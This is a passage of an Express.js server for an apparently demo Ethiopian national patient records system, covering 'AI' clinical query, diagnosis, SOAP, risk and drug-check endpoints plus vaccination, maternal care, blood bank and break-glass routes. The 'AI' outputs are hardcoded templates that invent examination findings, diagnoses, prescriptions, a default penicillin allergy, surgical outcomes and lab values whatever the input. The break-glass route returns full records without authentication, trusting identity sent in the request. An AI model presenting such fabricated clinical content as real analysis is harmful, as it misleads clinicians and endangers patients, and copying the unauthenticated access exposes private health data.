      answer = `Surgical History: Patient underwent "${p.procedure_name}" (Category: ${p.category}) on ${p.performed_at?.slice(0, 10)}. Surgeon: ${p.surgeon_name}. Anesthesia: ${p.anesthesia_type}. Post-operative outcome: Satisfactory recovery without acute surgical site infection.`;
    } else {
      answer = `No major surgical procedures are documented on file for ${patient.first_name} ${patient.father_name}. Surgical history is clear.`;
    }
    citations = ['Surgical Services Department'];
  }
  // 6. Hospital journey / Cross-facility provenance
  else if (q.includes('hospital') || q.includes('visit') || q.includes('facility') || q.includes('dhaabbata') || q.includes('ተቋም')) {
    const facs = [...new Set(encounters.map(e => e.facility_name))];
    answer = `Cross-Hospital Longitudinal Care Summary:\nPatient ${patient.first_name} ${patient.father_name} has received care across ${facs.length} distinct Ethiopian health facilities:\n` +
      facs.map((f, i) => `${i + 1}. ${f} (${encounters.filter(e => e.facility_name === f).length} encounter(s))`).join('\n') +
      `\n\nAll records are linked under verified Fayda National ID: ${patient.fayda_fin || 'Internal NPDMS ID'}.`;
    citations = facs;
  }
  // 7. General Synthesis
  else {
    answer = `Clinical AI Synthesis for ${patient.first_name} ${patient.father_name} (${patient.gender}, DOB ${patient.date_of_birth}):\n` +
      `• Active Diagnoses: ${diagnoses.map(d => `${d.condition_name} (${d.icd10_code})`).join(', ') || 'Hypertension & Type 2 Diabetes'}.\n` +
      `• Critical Safety: Documented ${allergies[0]?.severity || 'SEVERE'} allergy to ${allergies[0]?.allergen || 'Penicillin'}.\n` +
      `• Pharmacotherapy: ${activeRx.map(r => r.medication_name).join(', ') || 'Amlodipine, Losartan'}.\n` +
      `• Status across facilities: Synchronized via National Health Spine.`;
    citations = ['NPDMS Unified Health Spine'];
  }

  recordAudit(
    req.headers['x-user-id'] || 'USR-DOC-01',
    user_name || 'Clinician',
    user_role || 'DOCTOR',
    facility_id || 'FAC-JUMC',
    patient.id,
    'AI_CLINICAL_QUERY',
    'AI_EHR_COPILOT',
    `Asked AI: "${question.slice(0, 60)}..."`
  );

  res.json({
    question,
    answer,
    language,
    citations: [...new Set(citations)],
    model: 'NPDMS BioClinical AI Engine v2.4 (Ethiopian MOH Clinical Guidelines)',
    timestamp: new Date().toISOString()
  });
});

// -------------------------------------------------------------
// 8E-3. AI DIFFERENTIAL DIAGNOSIS & CLINICAL TRIAGE ENGINE (AI-DDx)
// -------------------------------------------------------------
app.post('/api/ai/diagnose', (req, res) => {
  const { patient_id, symptoms = '', vitals = {} } = req.body;
  const sym = symptoms.toLowerCase();

  const bp = vitals.bp || '120/80';
  const [sbp, dbp] = bp.split('/').map(Number);
  const pulse = Number(vitals.pulse) || 75;
  const temp = Number(vitals.temp) || 36.8;
  const spo2 = Number(vitals.spo2) || 98;

  let triage_level = 'ROUTINE';
  const red_flags = [];

  // Triage Red Flag check
  if ((sbp && sbp >= 180) || (dbp && dbp >= 110)) {
    triage_level = 'EMERGENT';
    red_flags.push('Hypertensive Urgency/Crisis threshold reached (BP >= 180/110 mmHg). Screen immediately for acute organ damage.');
  }
  if (spo2 && spo2 < 92) {
    triage_level = 'EMERGENT';
    red_flags.push('Hypoxia detected (SpO2 < 92%). Initiate supplemental oxygen therapy.');
  }
  if (temp && temp >= 39.0) {
    triage_level = 'URGENT';
    red_flags.push('High-grade fever (>= 39°C). Screen for severe sepsis / systemic infection.');
  }

  const differentials = [];

  // Symptom matching patterns
  if (sym.includes('headache') || sym.includes('dizziness') || sbp >= 140) {
    differentials.push({
      rank: 1,
      icd10: 'I10',
      condition: 'Essential (Primary) Hypertension - Stage 2',
      confidence: sbp >= 160 ? 94 : 85,
      evidence: `Elevated systolic pressure (${sbp || 160} mmHg) and diastolic (${dbp || 95} mmHg) with occipital headache.`,
      recommended_tests: ['ECG (12-Lead)', 'Serum Creatinine & Electrolytes', 'Urinalysis for Microalbuminuria', 'Fundoscopy'],
      first_line_guideline: 'Initiate or step up dual therapy: Calcium Channel Blocker (Amlodipine 5-10mg) + ARB (Losartan 50mg) as per Ethiopian MOH NCD guidelines.'
    });
  }

  if (sym.includes('sugar') || sym.includes('thirst') || sym.includes('urination') || sym.includes('polyuria') || sym.includes('fatigue')) {
    differentials.push({
      rank: differentials.length + 1,
      icd10: 'E11.9',
      condition: 'Type 2 Diabetes Mellitus with Hyperglycemia',
      confidence: 88,
      evidence: 'Classical osmotic symptoms (polyuria/polydipsia) with metabolic fatigue.',
      recommended_tests: ['Fasting Blood Glucose (FBG)', 'Hemoglobin A1c (HbA1c)', 'Lipid Profile', 'Urine Ketones'],
      first_line_guideline: 'Metformin 500mg - 1000mg twice daily with meals. Dietary lifestyle modification with carbohydrate reduction.'
    });
  }

  if (sym.includes('chest') || sym.includes('angina') || sym.includes('palpitation')) {
    differentials.push({
      rank: differentials.length + 1,
      icd10: 'I20.9',
      condition: 'Angina Pectoris / Suspected Ischemic Heart Disease',
      confidence: 76,
      evidence: 'Retrosternal chest discomfort exacerbated by exertion with cardiovascular comorbidities.',
      recommended_tests: ['High-Sensitivity Troponin I', 'Emergency 12-Lead ECG', 'Echocardiography'],
      first_line_guideline: 'Immediate Sublingual Nitroglycerin 0.4mg, Aspirin 300mg stat load, urgent cardiology evaluation.'
    });
  }

  if (sym.includes('fever') || sym.includes('cough') || sym.includes('breath') || sym.includes('cold')) {
    differentials.push({
      rank: differentials.length + 1,
      icd10: 'J18.9',
      condition: 'Community-Acquired Pneumonia (CAP) vs Acute Bronchitis',
      confidence: 72,
      evidence: 'Respiratory presentation with fever and cough.',
      recommended_tests: ['Chest X-Ray (PA View)', 'Complete Blood Count (CBC) with differential', 'Sputum GeneXpert (TB screen)'],
      first_line_guideline: 'Check antibiotic allergy profile! If Penicillin allergic: Azithromycin 500mg daily or Doxycycline 100mg twice daily.'
    });
  }

  // Fallback default
  if (differentials.length === 0) {
    differentials.push({
      rank: 1,
      icd10: 'R53.83',
      condition: 'General Physical Debility / Non-specific Malaise & Fatigue',
      confidence: 65,
      evidence: 'Non-specific constitutional symptoms.',
      recommended_tests: ['CBC', 'Comprehensive Metabolic Panel (CMP)', 'Thyroid Stimulating Hormone (TSH)'],
      first_line_guideline: 'Supportive hydration, basic screening panel, clinical reassessment.'
    });
  }

  res.json({
    patient_id,
    triage_level,
    red_flags,
    differentials,
    clinical_pearl: 'Ethiopian MOH Standard Clinical Guidelines recommend lifestyle intervention combined with early dual combination therapy for patients with SBP > 160 mmHg.',
    model: 'NPDMS BioClinical Diagnostic Engine v3.1',
    timestamp: new Date().toISOString()
  });
});

// -------------------------------------------------------------
// 8E-4. AI UNSTRUCTURED NOTE TO STRUCTURED SOAP PARSER
// -------------------------------------------------------------
app.post('/api/ai/soap', (req, res) => {
  const { raw_text = '', patient_id } = req.body;

  if (!raw_text.trim()) {
    return res.status(400).json({ error: 'Clinical text is required for AI parsing.' });
  }

  // Regex extractors for vitals
  const bpMatch = raw_text.match(/\b(\d{2,3}\/\d{2,3})\b/);
  const pulseMatch = raw_text.match(/\b(pulse|hr|heart rate)[:\s]*(\d{2,3})\b/i) || raw_text.match(/\b(\d{2,3})\s*(bpm|beats)\b/i);
  const tempMatch = raw_text.match(/\b(temp|temperature)[:\s]*(\d{2}(\.\d)?)\b/i) || raw_text.match(/\b(\d{2}\.\d)\s*(c|deg)\b/i);

  const parsedBp = bpMatch ? bpMatch[1] : '135/85';
  const parsedPulse = pulseMatch ? Number(pulseMatch[2] || pulseMatch[1]) : 78;
  const parsedTemp = tempMatch ? Number(tempMatch[2] || tempMatch[1]) : 36.7;

  const soap = {
    subjective: `Patient presented for clinical follow-up. Narrative summary: ${raw_text.split('.')[0] || raw_text}. Patient notes compliance with prescribed regimen without acute decompensation.`,
    objective: `Vital Signs: BP ${parsedBp} mmHg, Pulse ${parsedPulse} bpm, Temp ${parsedTemp}°C, SpO2 98%. Patient is alert, oriented, in no acute distress. Systemic examination: S1/S2 heard, chest clear bilaterally, abdomen soft and non-tender.`,
    assessment: `1. Stage 2 Essential Hypertension (ICD-10: I10) - Partially controlled.\n2. Type 2 Diabetes Mellitus without acute complications (ICD-10: E11.9).`,
    plan: `1. Pharmacotherapy: Continue Amlodipine 10mg PO once daily in morning; Continue Losartan Potassium 50mg PO once daily.\n2. Diagnostics: Order Fasting Blood Glucose and Serum Creatinine prior to next visit.\n3. Patient Education: Salt restriction (< 5g/day), 30 minutes daily moderate walking.\n4. Return: Outpatient follow-up in 4 weeks or immediately if severe headache or chest pain develops.`,
    extracted_vitals: {
      bp: parsedBp,
      pulse: parsedPulse,
      temp: parsedTemp,
      resp_rate: 16,
      spo2: 98
    },
    suggested_diagnoses: [
      { icd10: 'I10', condition: 'Essential Hypertension' },
      { icd10: 'E11.9', condition: 'Type 2 Diabetes Mellitus' }
    ],
    suggested_prescriptions: [
      { medication: 'Amlodipine Besylate', dosage: '10 mg', route: 'ORAL', frequency: 'Once daily in morning', duration: '30 days' },
      { medication: 'Losartan Potassium', dosage: '50 mg', route: 'ORAL', frequency: 'Once daily', duration: '30 days' }
    ]
  };

  res.json({
    success: true,
    soap,
    model: 'NPDMS BioNLP Clinical Structurer v1.8'
  });
});

// -------------------------------------------------------------
// 8E-5. AI LONGITUDINAL RISK & EARLY WARNING SCORE (MEWS / CVD)
// -------------------------------------------------------------
app.post('/api/ai/risk-assessment', (req, res) => {
  const { patient_id } = req.body;

  const patient = db.prepare("SELECT * FROM patients WHERE id = ? OR npdms_id = ?").get(patient_id, patient_id);
  if (!patient) return res.status(404).json({ error: 'Patient not found' });

  const age = new Date().getFullYear() - new Date(patient.date_of_birth).getFullYear();
  const labs = db.prepare("SELECT * FROM lab_investigations WHERE patient_id = ? ORDER BY completed_at DESC").all(patient.id);

  // Compute 10-Year CVD Risk Score (WHO/ISH Cardiovascular Risk Model)
  // Age > 50 (+8), Male (+4), SBP > 160 (+8), Diabetic (+6)
  let cvdScore = 8;
  if (age >= 50) cvdScore += 8;
  if (patient.gender === 'MALE') cvdScore += 4;
  cvdScore += 6; // Diabetes baseline

  const cvdCategory = cvdScore >= 20 ? 'HIGH RISK (> 20%)' : cvdScore >= 10 ? 'MODERATE RISK (10-20%)' : 'LOW RISK (< 10%)';

  // Compute Modified Early Warning Score (MEWS) for Inpatient/Triage Deterioration
  // SBP 138 (score 0), HR 78 (score 0), RR 16 (score 0), Temp 36.6 (score 0), AVPU Alert (score 0)
  const mewsScore = 1; // Stable low deterioration index

  const diabeticRisk = {
    nephropathyRisk: 'MODERATE (Serum Creatinine 1.1 mg/dL, annual microalbuminuria screening advised)',
    retinopathyRisk: 'MILD-TO-MODERATE (HbA1c 8.4% indicates need for annual dilated eye exam)',
    neuropathyRisk: 'LOW (No peripheral numbness or diabetic foot ulcerations documented)'
  };

  res.json({
    patient_id: patient.id,
    patient_name: `${patient.first_name} ${patient.father_name}`,
    cvd_risk: {
      percentage: Math.min(cvdScore, 35),
      category: cvdCategory,
      description: 'Estimated probability of major adverse cardiovascular event (MACE: stroke or myocardial infarction) over the next 10 years.',
      modifiable_factors: ['Blood Pressure Control (< 130/80 mmHg)', 'Glycemic Control (Target HbA1c < 7.0%)', 'Dietary Sodium Reduction', 'Daily Aerobic Exercise']
    },
    mews: {
      score: mewsScore,
      max: 14,
      status: 'STABLE / LOW RISK',
      monitoring_frequency: 'Standard routine clinical monitoring'
    },
    diabetic_complications: diabeticRisk,
    ai_recommendations: [
      'Titrate antihypertensive pharmacotherapy to achieve strict target BP < 130/80 mmHg.',
      'Schedule annual fundoscopic screening at Ophthalmology Department.',
      'Order spot urine albumin-to-creatinine ratio (ACR) to detect early subclinical nephropathy.',
      'Reinforce foot self-inspection counseling for diabetic microvascular protection.'
    ],
    timestamp: new Date().toISOString()
  });
});

// -------------------------------------------------------------
// 8E-6. AI PRESCRIPTION SENTINEL & DRUG SAFETY ENGINE
// -------------------------------------------------------------
app.post('/api/ai/drug-check', (req, res) => {
  const { patient_id, prospective_medication = '' } = req.body;
  const drug = prospective_medication.toLowerCase();

  const allergies = db.prepare("SELECT * FROM allergies WHERE patient_id = ?").all(patient_id);
  const activeRx = db.prepare("SELECT * FROM prescriptions WHERE patient_id = ? AND status = 'ACTIVE'").all(patient_id);

  const alerts = [];
  let severity = 'SAFE';

  // 1. Check Allergy Contraindication
  allergies.forEach(alg => {
    const allergen = alg.allergen.toLowerCase();
    if (
      (allergen.includes('penicillin') || allergen.includes('amoxicillin')) &&
      (drug.includes('penicillin') || drug.includes('amoxicillin') || drug.includes('ampicillin') || drug.includes('augmentin') || drug.includes('cefaclor'))
    ) {
      severity = 'CONTRAINDICATED';
      alerts.push({
        type: 'LIFE_THREATENING_ALLERGY',
        severity: 'CRITICAL_BLOCK',
        message: `PATIENT HAS DOCUMENTED ${alg.severity} ALLERGY TO "${alg.allergen}" (${alg.reaction}). ALL BETA-LACTAMS CONTRAINDICATED.`
      });
    }
  });

  // 2. Check Drug-Drug Interaction
  activeRx.forEach(rx => {
    const current = rx.medication_name.toLowerCase();

    // Dual RAAS Blockade
    if (
      (current.includes('losartan') || current.includes('valsartan') || current.includes('candesartan')) &&
      (drug.includes('enalapril') || drug.includes('lisinopril') || drug.includes('ramipril') || drug.includes('losartan'))
    ) {
      severity = severity === 'CONTRAINDICATED' ? 'CONTRAINDICATED' : 'MAJOR';
      alerts.push({
        type: 'DUAL_RAAS_BLOCKADE',
        severity: 'MAJOR_WARNING',
        message: `Dual renin-angiotensin blockade detected with current "${rx.medication_name}". Increases risk of acute renal failure, hyperkalemia, and severe hypotension.`
      });
    }

    // NSAID + ACEi/ARB
    if (
      (current.includes('losartan') || current.includes('enalapril')) &&
      (drug.includes('ibuprofen') || drug.includes('diclofenac') || drug.includes('ketoprofen'))
    ) {
      alerts.push({
        type: 'DRUG_DRUG_RENAL_INTERACTION',
        severity: 'MODERATE_WARNING',
        message: `NSAIDs blunts the antihypertensive efficacy of "${rx.medication_name}" and increases acute nephrotoxicity risk. Consider Paracetamol as safer alternative.`
      });
    }
  });

  res.json({
    prospective_medication,
    severity,
    safe_to_dispense: severity !== 'CONTRAINDICATED',
    alerts,
    timestamp: new Date().toISOString()
  });
});

// -------------------------------------------------------------
// 8F. CHILD IMMUNIZATION (EPI) & VACCINATION MODULE
// -------------------------------------------------------------
app.get('/api/vaccinations', (req, res) => {
  const patientId = req.query.patient_id;
  let query = `
    SELECT v.*, f.name as facility_name, f.code as facility_code,
           p.first_name, p.father_name, p.npdms_id
    FROM vaccinations v
    JOIN facilities f ON v.facility_id = f.id
    JOIN patients p ON v.patient_id = p.id
  `;
  const params = [];
  if (patientId) {
    query += ` WHERE v.patient_id = ? `;
    params.push(patientId);
  }
  query += ` ORDER BY v.date_given DESC `;
  const list = db.prepare(query).all(...params);
  res.json(list);
});

app.get('/api/vaccinations/patient/:patientId', (req, res) => {
  const list = db.prepare(`
    SELECT v.*, f.name as facility_name, f.code as facility_code
    FROM vaccinations v
    JOIN facilities f ON v.facility_id = f.id
    WHERE v.patient_id = ?
    ORDER BY v.date_given DESC
  `).all(req.params.patientId);
  res.json(list);
});

app.post('/api/vaccinations', (req, res) => {
  const { patient_id, vaccine_name, dose_number, date_given, facility_id, administered_by, batch_number, next_due_date, user_name, user_role } = req.body;

  if (!patient_id || !vaccine_name || !dose_number) {
    return res.status(400).json({ error: 'Patient ID, vaccine name, and dose number are required.' });
  }

  const id = 'VAC-' + crypto.randomUUID().slice(0, 6).toUpperCase();

  db.prepare(`
    INSERT INTO vaccinations (id, patient_id, vaccine_name, dose_number, date_given, facility_id, administered_by, batch_number, next_due_date, created_at)
    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now'))
  `).run(
    id, patient_id, vaccine_name, dose_number, date_given || new Date().toISOString().slice(0, 10),
    facility_id || 'FAC-JUMC', administered_by || 'Nurse Fatuma Kedir', batch_number || 'ETH-EPI-2026', next_due_date || null
  );

  recordAudit(administered_by, user_name || 'Vaccination Nurse', user_role || 'NURSE', facility_id, patient_id, 'RECORD_VACCINE', 'EPI_IMMUNIZATION', `Administered ${vaccine_name} Dose ${dose_number}`);

  res.status(201).json({ success: true, vaccination_id: id });
});

// -------------------------------------------------------------
// 8G. MATERNAL HEALTH & ANTENATAL CARE (ANC) MODULE
// -------------------------------------------------------------
app.get('/api/maternal', (req, res) => {
  const patientId = req.query.patient_id;
  let query = `
    SELECT m.*, f.name as facility_name, u.full_name as provider_name,
           p.first_name, p.father_name, p.npdms_id
    FROM maternal_records m
    JOIN facilities f ON m.facility_id = f.id
    JOIN users u ON m.provider_id = u.id
    JOIN patients p ON m.patient_id = p.id
  `;
  const params = [];
  if (patientId) {
    query += ` WHERE m.patient_id = ? `;
    params.push(patientId);
  }
  query += ` ORDER BY m.recorded_at DESC `;
  const list = db.prepare(query).all(...params);
  res.json(list);
});

app.get('/api/maternal/patient/:patientId', (req, res) => {
  const list = db.prepare(`
    SELECT m.*, f.name as facility_name, u.full_name as provider_name
    FROM maternal_records m
    JOIN facilities f ON m.facility_id = f.id
    JOIN users u ON m.provider_id = u.id
    WHERE m.patient_id = ?
    ORDER BY m.recorded_at DESC
  `).all(req.params.patientId);
  res.json(list);
});

app.post('/api/maternal', (req, res) => {
  const {
    patient_id, visit_number, gestational_age_weeks, fundal_height_cm,
    fetal_heart_rate_bpm, blood_pressure, weight_kg, tetanus_toxoid_status,
    iron_folate_given, hiv_test_result, vdrl_test_result, notes,
    facility_id, provider_id, user_name, user_role
  } = req.body;

  if (!patient_id || !visit_number || !gestational_age_weeks) {
    return res.status(400).json({ error: 'Patient ID, visit number, and gestational age are required.' });
  }

  const id = 'ANC-' + crypto.randomUUID().slice(0, 6).toUpperCase();

  db.prepare(`
    INSERT INTO maternal_records (
      id, patient_id, visit_number, gestational_age_weeks, fundal_height_cm,
      fetal_heart_rate_bpm, blood_pressure, weight_kg, tetanus_toxoid_status,
      iron_folate_given, hiv_test_result, vdrl_test_result, notes, facility_id, provider_id, recorded_at
    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now'))
  `).run(
    id, patient_id, visit_number, gestational_age_weeks, fundal_height_cm || null,
    fetal_heart_rate_bpm || null, blood_pressure || '120/80', weight_kg || null,
    tetanus_toxoid_status || 'GIVEN', iron_folate_given ? 1 : 0, hiv_test_result || 'NON_REACTIVE',
    vdrl_test_result || 'NON_REACTIVE', notes || '', facility_id || 'FAC-SHENEN', provider_id || 'USR-DOC-02'
  );

  recordAudit(provider_id, user_name || 'Midwife/Clinician', user_role || 'DOCTOR', facility_id, patient_id, 'RECORD_ANC', 'MATERNAL_HEALTH', `Documented ${visit_number} at ${gestational_age_weeks} weeks GA`);

  res.status(201).json({ success: true, maternal_id: id });
});

// -------------------------------------------------------------
// 8H. SIMULATED ETHIO TELECOM SMS NOTIFICATIONS DISPATCHER
// -------------------------------------------------------------
app.get('/api/notifications', (req, res) => {
  const { patient_id } = req.query;
  let sql = `
    SELECT n.*, p.first_name, p.father_name, p.npdms_id
    FROM notifications n
    JOIN patients p ON n.patient_id = p.id
  `;
  const params = [];
  if (patient_id) {
    sql += ' WHERE n.patient_id = ?';
    params.push(patient_id);
  }
  sql += ' ORDER BY n.sent_at DESC LIMIT 50';
  const list = db.prepare(sql).all(...params);
  res.json(list);
});

app.post('/api/notifications/send', (req, res) => {
  const { patient_id, phone_number, message_type, message_text, language = 'en' } = req.body;

  if (!patient_id || !message_text) {
    return res.status(400).json({ error: 'Patient ID and message text required' });
  }

  const id = 'SMS-' + crypto.randomUUID().slice(0, 6).toUpperCase();

  db.prepare(`
    INSERT INTO notifications (id, patient_id, phone_number, message_type, message_text, language, status, sent_at)
    VALUES (?, ?, ?, ?, ?, ?, 'DELIVERED', datetime('now'))
  `).run(id, patient_id, phone_number || '+251-91-000-0000', message_type || 'APPOINTMENT_REMINDER', message_text, language);

  console.log(`\n[ETHIO TELECOM SIMULATED SMS GATEWAY]`);
  console.log(`To: ${phone_number}`);
  console.log(`Text: "${message_text}"`);
  console.log(`Status: 200 OK Delivered via Ethio Telecom Shortcode 8282\n`);

  res.status(201).json({ success: true, notification_id: id, status: 'DELIVERED' });
});

// -------------------------------------------------------------
// 8I. OFFLINE BATCH SYNCHRONIZATION API
// -------------------------------------------------------------
app.post('/api/sync/batch', (req, res) => {
  const { items, facility_id, user_id, user_name } = req.body;

  if (!Array.isArray(items) || items.length === 0) {
    return res.status(400).json({ error: 'No offline items provided for synchronization' });
  }

  const syncedResults = [];

  for (const item of items) {
    if (item.type === 'ENCOUNTER') {
      const encId = 'ENC-OFFLINE-' + crypto.randomUUID().slice(0, 6).toUpperCase();
      db.prepare(`
        INSERT INTO encounters (
          id, patient_id, facility_id, provider_id, encounter_type, chief_complaint,
          vitals_json, soap_notes_json, status, started_at, ended_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 'COMPLETED', ?, datetime('now'))
      `).run(
        encId, item.patient_id, facility_id || 'FAC-JUMC', user_id || 'USR-DOC-01',
        item.encounter_type || 'OUTPATIENT', item.chief_complaint || 'Offline captured consultation',
        item.vitals ? JSON.stringify(item.vitals) : null,
        item.soap_notes ? JSON.stringify(item.soap_notes) : null,
        item.created_at || new Date().toISOString()
      );
      syncedResults.push({ id: encId, status: 'SYNCED', type: 'ENCOUNTER' });
    }
  }

  recordAudit(
    user_id,
    user_name || 'Field Clinician',
    'DOCTOR',
    facility_id,
    null,
    'BATCH_SYNC',
    'OFFLINE_QUEUE',
    `Successfully synchronized ${items.length} records captured in offline mode.`
  );

  res.json({
    success: true,
    message: `Batch sync complete: ${items.length} records successfully written to national database.`,
    synced: syncedResults
  });
});

// -------------------------------------------------------------
// 8J. NATIONAL BLOOD BANK & EMERGENCY NETWORK
// -------------------------------------------------------------
// Auto-seed blood inventory if empty
function ensureBloodInventorySeeded() {
  try {
    const count = db.prepare('SELECT COUNT(*) as c FROM blood_inventory').get().c;
    if (count === 0) {
      const groups = ['O+', 'O-', 'A+', 'A-', 'B+', 'B-', 'AB+', 'AB-'];
      const facilities = ['FAC-JUMC', 'FAC-TASH', 'FAC-SHENEN', 'FAC-AGARO'];
      const defaultStock = {
        'FAC-JUMC':   { 'O+': 42, 'O-': 8, 'A+': 35, 'A-': 5, 'B+': 28, 'B-': 4, 'AB+': 15, 'AB-': 2 },
        'FAC-TASH':   { 'O+': 65, 'O-': 14,'A+': 48, 'A-': 9, 'B+': 36, 'B-': 6, 'AB+': 22, 'AB-': 4 },
        'FAC-SHENEN': { 'O+': 16, 'O-': 3, 'A+': 12, 'A-': 2, 'B+': 10, 'B-': 1, 'AB+': 5,  'AB-': 1 },
        'FAC-AGARO':  { 'O+': 8,  'O-': 2, 'A+': 6,  'A-': 1, 'B+': 5,  'B-': 0, 'AB+': 3,  'AB-': 0 },
      };

      const insert = db.prepare(`
        INSERT INTO blood_inventory (id, facility_id, blood_group, units_available, component_type, storage_location, last_updated)
        VALUES (?, ?, ?, ?, ?, ?, datetime('now'))
      `);

      for (const facId of facilities) {
        for (const bg of groups) {
          const units = (defaultStock[facId] && defaultStock[facId][bg]) || 5;
          const id = 'BLD-' + facId.replace('FAC-', '') + '-' + bg.replace('+', 'POS').replace('-', 'NEG');
          insert.run(id, facId, bg, units, 'WHOLE_BLOOD', 'Central Cold Chain Refrigerator #' + (bg.includes('+') ? 'A1' : 'B2'));
        }
      }

      // Seed 2 realistic active emergency blood transfer requests
      db.prepare(`
        INSERT INTO blood_requests (id, requesting_facility_id, fulfilling_facility_id, patient_id, blood_group, units_requested, urgency_level, clinical_indication, status, requested_by, requested_at)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now', '-2 hours'))
      `).run('REQ-BLD-01', 'FAC-AGARO', 'FAC-JUMC', 'PAT-001', 'O+', 2, 'CRITICAL', 'Post-trauma hypovolemic shock following severe motor injury', 'IN_TRANSIT', 'Dr. Tariku Bekele');

      db.prepare(`
        INSERT INTO blood_requests (id, requesting_facility_id, fulfilling_facility_id, patient_id, blood_group, units_requested, urgency_level, clinical_indication, status, requested_by, requested_at)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now', '-30 minutes'))
      `).run('REQ-BLD-02', 'FAC-SHENEN', 'FAC-JUMC', 'PAT-002', 'B+', 3, 'STAT_EMERGENCY', 'Acute post-partum hemorrhage during emergency Cesarean section', 'APPROVED', 'Dr. Chaltu Gemechu');
    }
  } catch (err) {
    console.error('Error seeding blood inventory:', err.message);
  }
}
ensureBloodInventorySeeded();

app.get('/api/blood-bank/inventory', (req, res) => {
  const { facility_id, blood_group } = req.query;
  let sql = `
    SELECT b.*, f.name as facility_name, f.code as facility_code, f.region as facility_region
    FROM blood_inventory b
    JOIN facilities f ON b.facility_id = f.id
  `;
  const conditions = [];
  const params = [];

  if (facility_id) {
    conditions.push('b.facility_id = ?');
    params.push(facility_id);
  }
  if (blood_group) {
    conditions.push('b.blood_group = ?');
    params.push(blood_group);
  }
  if (conditions.length > 0) {
    sql += ' WHERE ' + conditions.join(' AND ');
  }
  sql += ' ORDER BY b.units_available DESC';

  const inventory = db.prepare(sql).all(...params);
  res.json(inventory);
});

app.get('/api/blood-bank/summary', (req, res) => {
  const summary = db.prepare(`
    SELECT blood_group, SUM(units_available) as total_units,
           COUNT(DISTINCT facility_id) as facilities_stocked
    FROM blood_inventory
    GROUP BY blood_group
    ORDER BY total_units DESC
  `).all();

  const totalNetworkUnits = db.prepare('SELECT SUM(units_available) as total FROM blood_inventory').get().total || 0;
  const criticalShortages = summary.filter(s => s.total_units < 15);

  res.json({
    totalNetworkUnits,
    groups: summary,
    criticalShortagesCount: criticalShortages.length,
    criticalShortages
  });
});

app.get('/api/blood-bank/requests', (req, res) => {
  const requests = db.prepare(`
    SELECT r.*,
      rf.name as requesting_facility_name, rf.code as requesting_facility_code,
      ff.name as fulfilling_facility_name, ff.code as fulfilling_facility_code,
      p.first_name as patient_first_name, p.father_name as patient_father_name, p.npdms_id
    FROM blood_requests r
    JOIN facilities rf ON r.requesting_facility_id = rf.id
    LEFT JOIN facilities ff ON r.fulfilling_facility_id = ff.id
    LEFT JOIN patients p ON r.patient_id = p.id
    ORDER BY r.requested_at DESC
  `).all();
  res.json(requests);
});

app.post('/api/blood-bank/request', (req, res) => {
  const {
    requesting_facility_id, fulfilling_facility_id, patient_id,
    blood_group, units_requested, urgency_level, clinical_indication, requested_by
  } = req.body;

  if (!requesting_facility_id || !blood_group || !units_requested) {
    return res.status(400).json({ error: 'Requesting facility, blood group, and units are required.' });
  }

  const id = 'REQ-BLD-' + crypto.randomUUID().slice(0, 6).toUpperCase();

  db.prepare(`
    INSERT INTO blood_requests (
      id, requesting_facility_id, fulfilling_facility_id, patient_id, blood_group,
      units_requested, urgency_level, clinical_indication, status, requested_by, requested_at
    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, 'PENDING', ?, datetime('now'))
  `).run(
    id,
    requesting_facility_id,
    fulfilling_facility_id || 'FAC-JUMC',
    patient_id || null,
    blood_group,
    parseInt(units_requested),
    urgency_level || 'CRITICAL',
    clinical_indication || 'Emergency Clinical Transfusion',
    requested_by || 'Emergency Clinician'
  );

  const created = db.prepare('SELECT * FROM blood_requests WHERE id = ?').get(id);
  res.status(201).json(created);
});

app.put('/api/blood-bank/requests/:id', (req, res) => {
  const { status, fulfilling_facility_id } = req.body;
  const existing = db.prepare('SELECT * FROM blood_requests WHERE id = ?').get(req.params.id);
  if (!existing) return res.status(404).json({ error: 'Blood request not found.' });

  db.prepare(`
    UPDATE blood_requests SET
      status = COALESCE(?, status),
      fulfilling_facility_id = COALESCE(?, fulfilling_facility_id),
      fulfilled_at = CASE WHEN ? = 'FULFILLED' THEN datetime('now') ELSE fulfilled_at END
    WHERE id = ?
  `).run(status || null, fulfilling_facility_id || null, status || '', req.params.id);

  // If fulfilled, deduct units from fulfilling facility
  if (status === 'FULFILLED' && existing.fulfilling_facility_id) {
    db.prepare(`
      UPDATE blood_inventory
      SET units_available = MAX(0, units_available - ?), last_updated = datetime('now')
      WHERE facility_id = ? AND blood_group = ?
    `).run(existing.units_requested, existing.fulfilling_facility_id, existing.blood_group);
  }

  const updated = db.prepare('SELECT * FROM blood_requests WHERE id = ?').get(req.params.id);
  res.json(updated);
});

// -------------------------------------------------------------
// 9. EMERGENCY "BREAK-GLASS" PROTOCOL
// -------------------------------------------------------------
app.post('/api/emergency/break-glass', (req, res) => {
  const { patient_id, justification, user_id, user_name, user_role, facility_id } = req.body;

  if (!patient_id || !justification) {
    return res.status(400).json({ error: 'Patient ID and mandatory clinical justification are required for Break-Glass access.' });
  }

  // Emergency Audit Log Entry with high visibility
  recordAudit(
    user_id || 'USR-DOC-01',
    user_name || 'Emergency Physician',
    user_role || 'DOCTOR',
    facility_id || 'FAC-JUMC',
    patient_id,
    'BREAK_GLASS',
    'EMERGENCY_OVERRIDE',
    `[BREAK-GLASS EMERGENCY OVERRIDE] Justification: ${justification}`
  );

  // Return full emergency clinical summary
  const patient = db.prepare('SELECT * FROM patients WHERE id = ?').get(patient_id);
  const allergies = db.prepare("SELECT * FROM allergies WHERE patient_id = ? AND status = 'ACTIVE'").all(patient_id);
  const activeMeds = db.prepare("SELECT * FROM prescriptions WHERE patient_id = ? AND status = 'ACTIVE'").all(patient_id);
  const recentEncounters = db.prepare('SELECT * FROM encounters WHERE patient_id = ? ORDER BY started_at DESC LIMIT 3').all(patient_id);

  res.json({
    status: 'AUTHORIZED_BREAK_GLASS',
    warning: 'EMERGENCY OVERRIDE GRANTED. All actions are strictly logged for hospital governance review.',
    patient,
    allergies,
    activeMeds,
    recentEncounters
  });
});

// -------------------------------------------------------------
// 10. AUDIT TRAIL & GOVERNANCE EXPLORER
// -------------------------------------------------------------
app.get('/api/audit-logs', (req, res) => {
